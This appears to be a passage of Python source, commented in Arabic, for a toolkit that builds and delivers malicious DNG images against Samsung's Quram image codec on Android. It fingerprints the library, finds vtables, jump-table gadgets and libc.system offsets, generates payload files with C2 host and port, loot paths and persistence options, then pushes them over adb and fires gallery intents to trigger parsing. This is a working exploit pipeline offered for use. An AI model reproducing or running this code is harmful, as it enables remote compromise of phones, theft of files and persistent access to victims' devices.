    "gadget.check_ihdr": "resolve -f lib.so --apply (+ qrecon/sigs.json)",
    "gadget.ink64": "resolve -f lib.so --apply (+ sigs)",
    "gadget.ink_data64": "resolve -f lib.so --apply (+ sigs)",
    "gadget.read_io2": "resolve -f lib.so --apply (+ sigs)",
    "libc.system_delta": "analyze --libc /path/libc.so",
    "libc.sysprop_off": "analyze --libc /path/libc.so",
}


def ph_census(a):
    lib = _pick_lib(a)
    if not lib:
        print("    ! -f lib.so")
        return 2
    raw = Path(lib).read_bytes()
    txt = raw.decode("latin-1")
    out = {"lib": lib, "size": len(raw), "counts": {}, "names": []}
    for k in ("QuramDngOpcode", "DeltaPerColumn", "TrimBounds", "MapTable",
              "_ZTI", "_ZTV", "Opcode", "Dng"):
        out["counts"][k] = txt.count(k)
    for m in re.finditer(r"[0-9]{1,2}QuramDngOpcode[A-Za-z0-9_]+", txt):
        if m.group(0) not in out["names"]:
            out["names"].append(m.group(0))
    out["names"] = sorted(out["names"], key=len)[:40]
    jw("census.json", out)
    for k, v in out["counts"].items():
        print(f"    {k:<16} {v}")
    for n in out["names"]:
        print(f"    name: {n}")
    if not out["counts"]["QuramDngOpcode"]:
        print("    ~ لا أسماء أصناف: المسار الوحيد هو جدول القفز")
    return 0 if out["counts"]["QuramDngOpcode"] else 1


def ph_why(a):
    lib = _pick_lib(a)
    if not lib:
        print("    ! no library — discover أو -f lib.so")
        return 2
    try:
        e = load_elf(lib)
    except Exception as ex:
        print(f"    ! {type(ex).__name__}: {ex}")
        return 2
    d = {"lib": lib, "steps": {}, "blocker": None}
    if getattr(e, "is32", False):
        return _why32(e, lib, d, jw)

    def step(name, ok, note=""):
        d["steps"][name] = {"ok": bool(ok), "note": note}
        if not ok and d["blocker"] is None:
            d["blocker"] = name
        print(f"    {'OK ' if ok else 'NO '} {name:<16} {note}")

    text = e.sec(".text")
    step("elf", True, f"{lib} ({len(e.raw)} bytes)")
    step(".text", bool(text),
         f"{text['addr']:#x}+{text['size']:#x}" if text else "قسم مفقود")
    step("dynsym", bool(e.syms()), f"{len(e.syms())} symbol")
    step("data", bool(e.sec(".data.rel.ro") or e.sec(".data")), "قسم بيانات")
    if not text:
        jw("why.json", d)
        return 1
    t0, t1 = e.va2off(text["addr"]), e.va2off(text["addr"]) + text["size"]
    nbr = sum(1 for o in range(t0, t1 - 4, 4)
              if (_w(e.raw, o) & 0xFFFFFC1F) == 0xD61F0000)
    step("br_xN", True, f"{nbr} تعليمة br")
    b, t, n = find_jump_table(e, t0, t1)
    step("jump_table", bool(b and t), f"table={t} base={b}")
    for c in CLS:
        ztv = find_ztv(e, c)
        if ztv:
            step(f"ztv.{c}", plausible_vt(e, ztv + 16), f"{ztv:#x}")
        ti = src = None
        try:
            ti = find_rtti(e, c)
            src = "symtab"
            if not ti:
                ti = rtti_by_ptr(e, c)
                src = "ptr"
            if not ti:
                ti = rtti_by_name(e, c)
                src = "name"
        except Exception as ex:
            step(f"rtti.{c}", False, f"{type(ex).__name__}: {ex}")
            continue
        step(f"rtti.{c}", bool(ti), f"{src} ti={ti:#x}" if ti else "الاسم غير موجود")
        if not ti:
            continue
        cands = vtables_after(e, ti)
        good = [v for v in cands if plausible_vt(e, v)]
        step(f"vt.{c}", bool(good),
             f"{len(cands)} مرشح / {len(good)} صالح" + (f" {good[0]:#x}" if good else ""))
        if not good:
            rel = find_vtables_relaxed(e).get(c) or []
            step(f"relaxed.{c}", bool(rel), f"{len(rel)} مرشح")
    jw("why.json", d)
    if d["blocker"]:
        print(f"    blocker={d['blocker']}")
    return 0 if not d["blocker"] else 1


def _why32(e, lib, d, jw_):
    d["arch"] = "armeabi-v7a"
    text = e.sec(".text")
    d["steps"]["elf"] = {"ok": True, "note": f"{lib} ({len(e.raw)} bytes)"}
    d["steps"][".text"] = {"ok": bool(text), "note": "arm32"}
    print(f"    OK  elf              {lib}")
    print(f"    {'OK ' if text else 'NO '} .text")
    got = arm_dispatch(e)
    if not got:
        d["blocker"] = "jump_table32"
        d["steps"]["jump_table32"] = {"ok": False, "note": "لا مطابقة"}
        print("    NO  jump_table32    لا مطابقة لبادئة الموزّع")
        jw_("why.json", d)
        return 1
    base, hs = got
    d["steps"]["jump_table32"] = {"ok": True, "note": f"base={base:#x}"}
    print(f"    OK  jump_table32    base={base:#x} n={len(hs)}")
    for i, va in hs.items():
        cls, alloc, names = ARM_OPCODES[i]
        vt = arm_vtable_of(e, va, names)
        d["steps"][f"vt.{cls}"] = {"ok": bool(vt), "note": f"handler={va:#x}"}
        print(f"    {'OK ' if vt else 'NO '} vt.{cls:<18} handler={va:#x} "
              f"vt={vt if vt is None else hex(vt)}")
        if not vt and cls in CLS and d["blocker"] is None:
            d["blocker"] = f"vt.{cls}"
    jw_("why.json", d)
    return 0 if not d["blocker"] else 1


def ph_fill(a):
    t = jr("target.json") or {}
    g = t.get("gaps") or exploit_gaps(t)
    if not g:
        print("    no gaps — keys complete")
        for p in (t.get("problems") or []):
            print(f"    BAD {p}")
        return 0 if not t.get("problems") else 1
    for k in g:
        print(f"    GAP {k:<22} {FILL_HINT.get(k, '?')}")
    for p in (t.get("problems") or []):
        print(f"    BAD {p}")
    print(f"    {len(g)} gap(s)")
    return 1


def ph_check(a):
    t = jr("target.json") or {}
    probs = []
    if not t:
        probs.append("target.json missing")
    else:
        g = exploit_gaps(t)
        if g:
            probs.append(f"{len(g)} gap(s): {', '.join(g)}")
        errs, _ = exploit_check(t)
        probs += errs
    if not (jr("dex_run.json") or {}).get("quram"):
        probs.append("quram never loaded — dex --install -f IMG.dng")
    if not (jr("validation_report.json") or {}).get("ok"):
        probs.append("validation not OK")
    c = consistency()
    if not c["ok"]:
        probs.append(f"inconsistent evidence: {'; '.join(c['notes'])}")
    for p in probs:
        print(f"    ! {p}")
    print(f"    ready={not probs}")
    return 0 if not probs else 1


def run_id(sha=None):
    h = hashlib.sha256(((sha or "nolib") + str(time.time_ns())).encode())
    return h.hexdigest()[:12]


def stamp(kind, extra=None):
    """يختم كل مخرج بمعرّف التشغيل الموحد (المربوط ببصمة المكتبة)."""
    lab = jr("lab.json") or {}
    t = jr("target.json") or {}
    sha = lab.get("lib_sha256") or (t.get("identity") or {}).get("sha256")
    rid = lab.get("run_id") or run_id(sha)
    if not lab.get("run_id"):
        lab = {"run_id": rid, "ts": int(time.time()), "lib_sha256": sha,
               "device": (jr("device_info.json") or {}).get("props", {})
               .get("ro.build.fingerprint")}
        jw("lab.json", lab)
    runs = jr("runs.json") or {"runs": []}
    rec = {"run_id": rid, "ts": int(time.time()), "kind": kind, "lib_sha256": sha}
    rec.update(extra or {})
    runs["runs"].append(rec)
    jw("runs.json", runs)
    return rid


def consistency():
    """هل كل المخرجات تنتمي إلى المكتبة/التشغيل نفسهما؟"""
    lab = jr("lab.json") or {}
    t = jr("target.json") or {}
    sha = (t.get("identity") or {}).get("sha256")
    out = {"ok": True, "notes": []}
    if not lab:
        out["ok"] = False
        out["notes"].append("لا lab.json — لا سجل موحد بين التجارب")
        return out
    if sha and lab.get("lib_sha256") and sha != lab["lib_sha256"]:
        out["ok"] = False
        out["notes"].append("بصمة المكتبة مختلفة بين التحليل والتجربة "
                            f"({sha[:12]} / {lab['lib_sha256'][:12]})")
    for k in ("elf_analysis.json", "dex_run.json", "trigger.json", "run.json"):
        d = jr(k) or {}
        rid = d.get("run_id")
        if rid and lab.get("run_id") and rid != lab["run_id"]:
            out["notes"].append(f"{k} من تشغيل آخر ({rid})")
            out["ok"] = False
    return out


def ph_runs(a):
    runs = (jr("runs.json") or {}).get("runs") or []
    lab = jr("lab.json") or {}
    print(f"    lab.run_id={lab.get('run_id')} lib={str(lab.get('lib_sha256'))[:16]}")
    for r in runs[-40:]:
        print(f"    {r.get('ts')} {r.get('kind'):<8} {r.get('run_id')} "
              f"{str(r.get('lib_sha256'))[:12]}")
    c = consistency()
    print(f"    consistent={c['ok']}")
    for n in c["notes"]:
        print(f"    ! {n}")
    return 0 if c["ok"] else 1


def host(*cmd):
    try:
        p = subprocess.run(list(cmd), capture_output=True, timeout=180)
        return p.returncode, p.stdout.decode("utf-8", "replace"), \
            p.stderr.decode("utf-8", "replace")
    except (FileNotFoundError, subprocess.TimeoutExpired) as ex:
        return 127, "", type(ex).__name__


LAB_JAVA = """import java.io.*;
public class L {
  public static void main(String[] a) throws Exception {
    try { System.loadLibrary("imagecodec.quram"); }
    catch (Throwable t) { System.out.println("LOADERR " + t); }
    BufferedReader r = new BufferedReader(new FileReader("/proc/self/maps"));
    String l;
    while ((l = r.readLine()) != null)
      if (l.contains("libimagecodec.quram") || l.contains("libc.so"))
        System.out.println("MAP " + l);
    r.close();
    System.out.println("READY"); System.out.flush();
    Thread.sleep(15000);
    Class.forName("QuramDngBitmap").getMethod("decodeFile", String.class)
         .invoke(null, a[0]);
  }
}
"""


def ph_lab(a):
    """تجربة L.java تحت معرّف التشغيل نفسه، مع تسجيل الخرائط والأساس."""
    lib = _pick_lib(a) or (jr("target.json") or {}).get("lib_path")
    fp = lib_fingerprint(lib) if lib and Path(lib).exists() else {}
    dev = (jr("device_info.json") or {}).get("props", {})
    rid = run_id(fp.get("sha256"))
    lab = {"run_id": rid, "ts": int(time.time()), "lib": fp or None,
           "lib_sha256": fp.get("sha256"), "model": dev.get("ro.product.model"),
           "device": dev.get("ro.build.fingerprint"),
           "identity": identity_verdict(fp)["verdict"] if fp else "unknown"}
    jw("lab.json", lab)
    print(f"    run_id={rid} lib={str(fp.get('sha256'))[:16]} "
          f"identity={lab['identity']}")
    if not fp:
        print("    ! لا مكتبة — سجّل lab بلا بصمة، الاتساق سيبقى مفتوحًا")
        return 2
    res = {"run_id": rid, "ts": int(time.time()), "status": "no-toolchain"}
    hx = WORK / "L.dex"
    if getattr(a, "build", False) or not hx.exists():
        srcf = WORK / "L.java"
        srcf.write_text(LAB_JAVA)
        out = WORK / "lout"
        out.mkdir(exist_ok=True)
        rc, _, err = host("javac", "-source", "8", "-target", "8", "-d",
                          str(out), str(srcf))
        if rc == 0:
            rc2, _, err2 = host("d8", "--min-api", "26", "--output",
                                str(WORK / "ldex"), str(out / "L.class"))
            if rc2 != 0:
                res["status"] = f"d8: {err2.strip()[:120]}"
        else:
            res["status"] = f"javac: {err.strip()[:120]}"
        built = WORK / "ldex" / "classes.dex"
        if built.exists():
            hx.write_bytes(built.read_bytes())
            res["status"] = "built"
    if not hx.exists():
        print(f"    ! الحاضنة غير متاحة ({res['status']})")
        jw("lab_run.json", res)
        return 1
    res["harness_sha256"] = hashlib.sha256(hx.read_bytes()).hexdigest()
    ADB.run("push", str(hx), "/data/local/tmp/l.dex")
    ADB.sh("chmod 644 /data/local/tmp/l.dex")
    ADB.sh("rm -f /data/local/tmp/m.txt")
    ADB.sh("app_process -Djava.class.path=/data/local/tmp/l.dex "
           "/system/bin L /sdcard/DCIM/qrecon.dng > /data/local/tmp/m.txt 2>&1 &")
    time.sleep(3)
    ADB.sh("cp /proc/$(pidof L 2>/dev/null)/maps /data/local/tmp/lmaps.txt 2>/dev/null")
    maps = ADB.sh("cat /data/local/tmp/m.txt")[1]
    lm = ADB.sh("cat /data/local/tmp/lmaps.txt")[1]
    ADB.sh("pkill -9 -f 'bin L' 2>/dev/null")
    base = None
    for line in (maps + "\n" + lm).splitlines():
        if "libimagecodec.quram.so" not in line:
            continue
        tok = line.split("MAP ", 1)[1] if "MAP " in line else line
        head = tok.split()[0] if tok.split() else ""
        if "-" in head:
            base = head.split("-")[0]
            break
    res.update({"out": maps[-4000:], "loaderr": "LOADERR" in maps,
                "ready": "READY" in maps, "mapped_base": base,
                "maps_quram": bool(base)})
    res["status"] = "loaded" if base else ("loaderr" if res["loaderr"] else "unknown")
    jw("lab_run.json", res)
    stamp("lab", {"status": res["status"], "mapped_base": base})
    print(f"    status={res['status']} base={base} ready={res['ready']}")
    for l in maps.strip().splitlines()[:10]:
        print(f"    | {l[:150]}")
    return 0 if base else 1


def ph_dex(a):
    dex = build_dex()
    p = WORK / "q.dex"
    p.write_bytes(dex)
    jw("dex.json", {"path": str(p), "size": len(dex),
                    "sha1": hashlib.sha1(dex).hexdigest()})
    print(f"    {p} {len(dex)} bytes")
    if not a.install:
        return 0
    ADB.run("push", str(p), "/data/local/tmp/q.dex")
    tgt = a.file or a.out
    if not Path(tgt).exists():
        print(f"    ! {tgt} مش موجود")
        return 2
    ADB.run("push", tgt, DEV)
    script = a.dex_script
    if script and Path(script).exists():
        ADB.run("push", script, "/data/local/tmp/q.sh")
        ADB.sh("chmod 700 /data/local/tmp/q.sh")
    else:
        ADB.sh("rm -f /data/local/tmp/q.sh")
    ADB.sh("rm -f /data/local/tmp/qrecon_maps.txt")
    arg2 = " /data/local/tmp/q.sh" if script and Path(script).exists() else ""
    cmd = ("CLASSPATH=/data/local/tmp/q.dex app_process /system/bin Q "
           f"{DEV}{arg2} 2>&1 & P=$!; ")
    cmd += "sleep 0.3; cp /proc/$P/maps /data/local/tmp/qrecon_maps.txt 2>/dev/null; "
    cmd += "wait $P"
    out = ADB.sh(cmd, timeout=90)[1]
    maps = WORK / "dex_maps.txt"
    ADB.run("pull", "/data/local/tmp/qrecon_maps.txt", str(maps))
    q = maps.read_text(errors="replace") if maps.exists() else ""
    res = {"out": out, "quram": "quram" in q, "maps": len(q.splitlines()),
           "script": arg2.strip() or None, "run_id": stamp("dex")}
    jw("dex_run.json", res)
    print(out.strip()[:600])
    if res["quram"]:
        print("    quram loaded in app_process")
    return 0 if res["quram"] or ("=" in out and "Exception" not in out) else 1

def ph_generate(a):
    tgt = jr("target.json") or {}
    if not tgt:
        print("    ! target.json missing — run analyze / rtti --apply first")
        return 2
    tgt.pop("_plain", None)
    if a.set:
        tgt = apply_sets(tgt, a.set)
        jw("target.json", tgt)
    try:
        r = generate(tgt, a.out, payload=a.payload, cmd=a.cmdline,
                     mode=a.delta_encoding, plane_mode=a.plane_mode,
                     cover=None if a.no_cover else a.cover, layout=a.param_layout,
                     host=a.c2_host, port=a.c2_port, dwell=a.dwell,
                     loot=a.loot_paths, persist=not a.no_persist,
                     jop_base=int(a.jop_base, 0) if a.jop_base else None,
                     size=a.size, plain=a.plain)
    except SystemExit as ex:
        print(f"    ! {ex}")
        return 2
    cmd = r.pop("cmd")
    jw("generate_report.json", r)
    ok, rep = validate_dng(Path(a.out).read_bytes(), a.delta_encoding,
                           a.param_layout, cmd, tgt)
    jw("validation_report.json", rep)
    print(f"    -> {a.out} {r['size']} bytes {r['wh'][0]}x{r['wh'][1]} "
          f"ops={r['ops']} full={r['full']} valid={ok}")
    if not r["full"]:
        print(f"    !! full=False (state={tgt.get('state')}) — بلوك JOP ما اشتغل")
        for x in (tgt.get("core_gaps") or []) + (tgt.get("aux_gaps") or []):
            print(f"    !! gap {x}")
        for x in (tgt.get("problems") or []):
            print(f"    !! {x}")
    for i in rep["issues"][:12]:
        print(f"    ! {i}")
    for w in rep["warn"][:6]:
        print(f"    ~ {w}")
    return 0 if ok else 1


def ph_inject(a):
    if not a.file or not a.payload:
        print("    ! -f base.dng --payload ops.bin")
        return 2
    try:
        out = inject(Path(a.file).read_bytes(), Path(a.payload).read_bytes())
    except SystemExit as ex:
        print(f"    ! {ex}")
        return 2
    Path(a.out).write_bytes(out)
    tgt = jr("target.json") or {}
    ok, rep = validate_dng(out, a.delta_encoding, a.param_layout, None, tgt)
    jw("validation_report.json", rep)
    print(f"    -> {a.out} {len(out)} bytes valid={ok}")
    for i in rep["issues"][:12]:
        print(f"    ! {i}")
    return 0 if ok else 1


def ph_inspect(a):
    if not a.file:
        print("    ! -f file.dng")
        return 2
    ins = inspect_tiff(a.file)
    jw("inspect.json", ins)
    print(f"    size={ins['size']} entries={len(ins['entries'])} "
          f"issues={len(ins['issues'])} wh={ins['width']}x{ins['height']}")
    if ins["width"] == 16 and ins["height"] == 16:
        print("    ~ 16x16: هندسة قديمة (النسخة الحالية 1x1 — أعد generate)")
    ids = [o["id"] for ops in ins["opcodes"].values() for o in ops[:1]]
    if any(i > 64 for i in ids):
        print("    ~ قوائم Opcode بترميز little-endian — ملف من نسخة قديمة")
    for i in ins["issues"][:20]:
        print(f"    ! {i}")
    return 0 if ins["ok"] else 1


def ph_validate(a):
    if not a.file:
        print("    ! -f file.dng")
        return 2
    tgt = jr("target.json") or {}
    ok, rep = validate_dng(Path(a.file).read_bytes(), a.delta_encoding,
                           a.param_layout, None, tgt)
    jw("validation_report.json", rep)
    print(f"    valid={ok} issues={len(rep['issues'])} warn={len(rep['warn'])}")
    for i in rep["issues"][:20]:
        print(f"    ! {i}")
    for w in rep["warn"][:8]:
        print(f"    ~ {w}")
    return 0 if ok else 1

def ph_context(a):
    r = {"channels": {}}
    ctx = ADB.sh("cat /proc/self/attr/current")[1].strip()
    tmpw = ADB.sh(": >/data/local/tmp/.w && rm -f /data/local/tmp/.w")[0] == 0
    sysw = ADB.sh(": >/system/.w && rm -f /system/.w")[0] == 0
    r["channels"]["adb-shell"] = {"ctx": ctx, "tmp_writable": tmpw,
                                  "system_writable": sysw}
    if ADB.sh("ls /data/local/tmp/q.dex")[0] == 0:
        c = ("CLASSPATH=/data/local/tmp/q.dex app_process /system/bin Q "
             f"{DEV} >/dev/null 2>&1 & P=$!; sleep 0.4; ")
        c += "cat /proc/$P/attr/current 2>/dev/null; wait $P"
        o = ADB.sh(c, timeout=30)[1]
        r["channels"]["app_process"] = {"ctx": o.strip() or None}
    for pkg in ("com.sec.android.gallery3d", "com.samsung.ipservice"):
        p = ADB.sh(f"pidof {pkg}")[1].strip()
        if p:
            r["channels"][pkg] = {"ctx": ADB.sh(f"cat /proc/{p}/attr/current")[1].strip(),
                                  "quram": proc_quram(p)}
    jw("context.json", r)
    for k, v in r["channels"].items():
        print(f"    {k}: {v.get('ctx')}")
    return 0


def components(pkg):
    out = ADB.sh(f"dumpsys package {pkg}")[1]
    acts, servs, cur = [], [], None
    for line in out.splitlines():
        s = line.strip()
        if s.startswith(("Activity Resolver Table", "Service Resolver Table")):
            cur = "a" if "Activity" in s else "s"
            continue
        m = s.split()
        if len(m) >= 2 and pkg in m[1] and "/" in m[1]:
            (acts if cur == "a" else servs).append(m[1])
    return sorted(set(acts))[:12], sorted(set(servs))[:8]


ACT_RANK = {"android.intent.action.VIEW": 0,
            "android.intent.action.EDIT": 1,
            "android.intent.action.SEND": 2}


def intent_table(pkg):
    out = ADB.sh(f"dumpsys package {pkg}")[1]
    triples, action, mime, mode = [], None, None, None
    for raw in out.splitlines():
        s = raw.strip()
        if not s:
            continue
        if s.startswith("Activity Resolver Table"):
            mode, action, mime = "a", None, None
            continue
        if s.startswith(("Service Resolver Table", "Receiver Resolver Table",
                         "Provider Resolver Table", "Registered ContentProviders")):
            mode = None
            continue
        if mode != "a":
            continue
        if s.startswith(("Non-Data Actions:", "MIME Typed Actions:",
                         "Schemes:", "Category Groups:")):
            continue
        if s.startswith("android.intent.action."):
            action, mime = s.rstrip(":"), None
            continue
        if s.startswith("cmp="):
            if action and mime:
                triples.append((action, mime, s.split()[0][4:]))
            continue
        m = re.match(r"^[0-9a-f]{6,}\s+(\S+/\S+)\s+filter\s+[0-9a-f]{6,}$", s)
        if m:
            if action and mime:
                triples.append((action, mime, m.group(1)))
            continue
        if "/" in s and " " not in s and not s.endswith(":"):
            mime = s
    if not triples:
        for act in ("android.intent.action.VIEW", "android.intent.action.EDIT",
                    "android.intent.action.SEND"):
            for mt in (MIME, "image/dng", "image/*", "*/*"):
                q = ADB.sh(f"cmd package query-activities -a {act} -t {mt}")[1]
                pkg = cls = None
                in_act = False
                for line in q.splitlines():
                    t = line.strip()
                    mh = re.search(r"ActivityInfo\{[0-9a-f]+\s+(\S+/\S+)\}", t)
                    if mh:
                        triples.append((act, mt, mh.group(1)))
                        continue
                    if t == "ActivityInfo:":
                        in_act, pkg, cls = True, None, None
                        continue
                    if not in_act:
                        continue
                    if t.startswith("name="):
                        if cls is None:
                            cls = t.split("=", 1)[1].strip()
                    elif t.startswith("packageName="):
                        if pkg is None:
                            pkg = t.split("=", 1)[1].strip()
                    elif t.startswith(("ApplicationInfo", "applicationInfo",
                                       "Activity #")):
                        if pkg and cls:
                            triples.append((act, mt, f"{pkg}/{cls}"))
                        in_act = False
                if pkg and cls:
                    triples.append((act, mt, f"{pkg}/{cls}"))
    return sorted(set(triples),
                  key=lambda x: (ACT_RANK.get(x[0], 9), x[1],
                                 not x[2].endswith("Activity")))

def media_id(path=DEV, wait=12):
    alt = path.replace("/sdcard/", "/storage/emulated/0/")
    wheres = (f"_data='{path}'", f"_data='{alt}'",
              f"_data LIKE '%{os.path.basename(path)}'",
              f"_display_name='{os.path.basename(path)}'")
    end = time.time() + wait
    while True:
        for w in wheres:
            out = ADB.sh(f"content query --uri {MS} --projection _id "
                         f"--sort \"_id DESC\" --where \"{w}\"")[1]
            for line in out.splitlines():
                if "_id=" in line:
                    v = line.split("_id=")[-1].split(",")[0].strip()
                    if v.isdigit():
                        return v
        if time.time() >= end:
            return None
        time.sleep(1)


def push_scan(f, wait=6, path=DEV):
    ADB.sh(f"rm -f {path}")
    if ADB.run("push", f, path)[0] != 0:
        return None
    ADB.sh(f"chmod 644 {path} 2>/dev/null")
    base = os.path.basename(path)
    ADB.sh(f"content delete --uri {MS} --where \"_display_name='{base}'\"")
    mid = None
    rc, out, _ = ADB.sh(f"content insert --uri {MS} "
                        f"--bind _display_name:s:{base} "
                        f"--bind mime_type:s:{MIME} "
                        f"--bind relative_path:s:DCIM/")
    print(f"    insert(rel) rc={rc} {(out or '').strip()[:120]}")
    for tok in out.split():
        tok = tok.strip(",.;")
        tail = tok.rstrip("/").rsplit("/", 1)[-1]
        if tok.startswith("content://") and tail.isdigit():
            mid = tail
            break
    if not mid:
        rc2, out2, _ = ADB.sh(f"content insert --uri {MS} --bind _data:s:{path} "
                              f"--bind _display_name:s:{base} "
                              f"--bind mime_type:s:{MIME}")
        print(f"    insert(_data) rc={rc2} {(out2 or '').strip()[:120]}")
        ADB.sh("content call --uri content://media --method scan_volume "
               "--arg external_primary")
        ADB.sh(f"am broadcast -a android.intent.action.MEDIA_SCANNER_SCAN_FILE "
               f"-d file://{path}")
    mid = mid or media_id(path, wait)
    print(f"    media_id={mid}")
    if mid:
        time.sleep(1)
    return mid


QLOG = ("QuramDng:*", "QuramCodec:*", "quram:*")


def logcat_dump(tail=400, buf=None, tags=None, fmt="threadtime"):
    """dump مقيد: -t يقطع الحجم، ومهلة 8s تمنع التعليق، والفلترة في بايثون
    بدل خط أنابيب grep على الجهاز (كان يعلّق على بافر ممتلئ)."""
    c = "logcat -d -t %d -v %s" % (int(tail), fmt)
    if buf:
        c += " -b " + buf
    if tags:
        c += " -s " + " ".join(tags)
    return ADB.sh(c, timeout=8)[1]


def quram_pids(dump):
    """pid -> عدد أسطر quram في dump بتنسيق threadtime (pid هو العمود 2)."""
    out = {}
    for line in dump.splitlines():
        if "quram" not in line.lower():
            continue
        p = line.split()
        if len(p) < 6 or not p[2].isdigit():
            continue
        out[p[2]] = out.get(p[2], 0) + 1
    return out


def proc_quram(pid, dump=None):
    """هل quram محمّلة في pid؟ /proc/<pid>/maps ممنوع على shell في 11+،
    فنسقط إلى dump مشترك يُمرَّر من poll_quram بدل استدعاء logcat لكل pid."""
    if not pid:
        return None
    out = ADB.sh(f"grep -c quram /proc/{pid}/maps 2>/dev/null", timeout=5)[1]
    if out.strip().isdigit():
        return int(out.strip()) > 0
    if dump is None:
        dump = logcat_dump(200, tags=QLOG)
    if not dump.strip():
        return None
    return str(pid) in quram_pids(dump)


def poll_quram(pattern, secs, step=0.8):
    """دورة واحدة = ps واحدة + dump واحد لكل المرشحين. ينتهي بعد أول إصابة
    بمدة سماح 1.5s بدل استهلاك --wait كاملًا على كل فحص."""
    keys = [k for k in pattern.split("|") if k]
    hit, seen, t0 = {}, set(), time.time()
    end, grace = t0 + max(secs, 0), min(1.5, max(secs, 0))
    while time.time() < end:
        ps = ADB.sh("ps -A -o PID,NAME 2>/dev/null", timeout=8)[1]
        if not ps.strip():
            ps = ADB.sh("ps -A 2>/dev/null", timeout=8)[1]
        cands = []
        for line in ps.splitlines():
            p = line.split()
            if len(p) < 2 or not p[0].isdigit():
                continue
            if keys and not any(k.lower() in p[1].lower() for k in keys):
                continue
            if p[1] not in hit:
                cands.append((p[0], p[1]))
        if cands:
            dump = logcat_dump(200, tags=QLOG)
            if dump.strip():
                hits = quram_pids(dump)
                for pid, name in cands:
                    if pid in hits:
                        hit[name] = True
                    elif pid not in seen:
                        seen.add(pid)
                        if proc_quram(pid, dump):
                            hit[name] = True
            else:
                for pid, name in cands:
                    if pid not in seen:
                        seen.add(pid)
                        if proc_quram(pid):
                            hit[name] = True
        if hit and time.time() - t0 >= grace:
            break
        time.sleep(step)
    return hit


def probe(f, action, mime, comp=None, uri=None, wait=5):
    ev = {"action": action, "mime": mime, "comp": comp, "uri": uri}
    ADB.sh("logcat -c", timeout=8)
    ADB.sh("logcat -b crash -c", timeout=8)
    # 0x1 = FLAG_GRANT_READ_URI_PERMISSION: يفرض على system_server فحص منح
    # shell على الـ URI، ويفشل بـ SecurityException (UID 2000) قبل resolve.
    cmd = f"am start -W -f 0x10000000 -a {action}"
    if uri:
        cmd += f" -d {uri}"
    else:
        cmd += " -d file://" + (str(f) if str(f).startswith("/") else DEV)
    if mime:
        cmd += f" -t {mime}"
    if action.endswith("SEND") and uri:
        cmd += f" -e android.intent.extra.STREAM {uri}"
    if comp:
        cmd += f" -n {comp}"
    rc, out, err = ADB.sh(cmd, timeout=25)
    txt = out or err
    if rc != 0 and "Permission Denial" in txt:
        cmd2 = cmd.replace("-f 0x10000000", "-f 0x10000001")
        cmd2 += " --grant-read-uri-permission"
        rc, out, err = ADB.sh(cmd2, timeout=25)
        txt = out or err
        ev["retry"] = "grant"
    ev["rc"] = rc
    if rc == 124:
        ev["slow"] = True
    bad = ("unable to resolve", "Bad component", "does not exist",
           "Permission Denial", "Error:")
    ev["started"] = rc == 0 and not any(b in txt for b in bad)
    if "Warning: Activity not started" in txt:
        ev["started"] = True
    ev["raw"] = txt.strip()[:200]
    if not ev["started"]:
        print(f"      rc={rc} {ev['raw'][:120]}")
    if ev["started"]:
        ev["quram"] = poll_quram("gallery3d|ipservice|cmh|photoretouching", wait)
    ev["crash"] = "quram" in logcat_dump(400, buf="crash").lower()
    return ev

def ph_trigger(a):
    if not a.file:
        print("    ! -f payload.dng")
        return 2
    mid = push_scan(a.file, max(a.wait, 18))
    uri = getattr(a, "uri", None) or (f"{MS}/{mid}" if mid else None)
    if uri:
        print(f"    uri={uri}")
    else:
        print("    ! media insert failed — file:// only (مرّر --uri <id>)")
    res = {"matrix": [], "media_id": mid, "hits": [], "run_id": stamp("trigger")}
    # مع --package لا يهم أي resolver يرد: انتظار قصير، و--fast يتخطاه كليًا.
    wres = min(a.wait, 3) if a.package else a.wait
    budget, t0, over = getattr(a, "budget", 240) or 240, time.time(), False
    res_u = [] if (a.package and not getattr(a, "matrix", False)) \
        else ([uri, None] if uri else [None])
    for u in res_u:
        for act, mt in (("android.intent.action.VIEW", MIME),
                        ("android.intent.action.VIEW", "image/*"),
                        ("android.intent.action.VIEW", None),
                        ("android.intent.action.SEND", MIME)):
            if over:
                break
            ev = probe(a.file, act, mt, None, u, wres)
            res["matrix"].append(ev)
            if ev.get("quram") and not getattr(a, "all_hits", False):
                over = True
            tag = ("QURAM" if ev.get("quram") else "crash" if ev["crash"]
                   else "nostart" if not ev["started"] else "-")
            print(f"    {tag:<7} <resolver> {act.split('.')[-1]} {mt} "
                  f"{'content' if u else 'file'}")
    for pkg in ([a.package] if a.package else PKGS):
        triples = intent_table(pkg)
        if not triples:
            print(f"    ! {pkg}: no intent table")
            continue
        seen = set()
        for action, mime, comp in triples:
            if over or time.time() - t0 > budget:
                print(f"    ! إيقاف بعد {time.time() - t0:.0f}s (إصابة أو سقف)")
                over = True
                break
            if action not in ("android.intent.action.VIEW",
                              "android.intent.action.EDIT",
                              "android.intent.action.SEND"):
                continue
            if a.mime and mime != a.mime:
                continue
            if getattr(a, "no_send", False) and action.endswith("SEND"):
                continue
            if mime not in (MIME, "image/dng", "image/tiff", "image/jpeg",
                            "image/*", "*/*"):
                continue
            if (action, mime, comp) in seen:
                continue
            seen.add((action, mime, comp))
            for u in ([uri, None] if uri else [None]):
                ev = probe(a.file, action, mime, comp, u, a.wait)
                res["matrix"].append(ev)
                if ev.get("quram") and not getattr(a, "all_hits", False):
                    over = True
                tag = ("QURAM" if ev.get("quram") else "crash" if ev["crash"]
                       else "nostart" if not ev["started"] else "-")
                print(f"    {tag:<7} {comp.split('/')[-1]} "
                      f"{action.split('.')[-1]} {mime} "
                      f"{'content' if u else 'file'}")
                if time.time() - t0 > budget:
                    over = True
                    break
    res["hits"] = [e for e in res["matrix"] if e.get("quram")]
    fg = ADB.sh("dumpsys activity activities | "
                "grep -m1 -E 'mResumedActivity|topResumedActivity'")[1].strip()
    if fg:
        print(f"    fg: {fg[:110]}")
    for pkg in ("com.sec.android.gallery3d", "com.samsung.ipservice"):
        pid = ADB.sh(f"pidof {pkg}")[1].strip()
        if pid:
            print(f"    {pkg} pid={pid} quram={proc_quram(pid)}")
    jw("trigger.json", res)
    rep = jr("generate_report.json") or {}
    if rep.get("canary"):
        jw("verify.json", {"canary": rep["canary"], "ts": int(time.time()),
                           "found": [], "net": [], "stale": [], "fired": False})
    print(f"    tested={len(res['matrix'])} quram_hits={len(res['hits'])} "
          f"elapsed={time.time() - t0:.0f}s")
    return 0 if res["hits"] else 1


def _rmtime(path):
    rc, out, _ = ADB.sh(f"stat -c %Y {path} 2>/dev/null")
    try:
        return int(out.strip())
    except ValueError:
        return 0


def ph_verify(a):
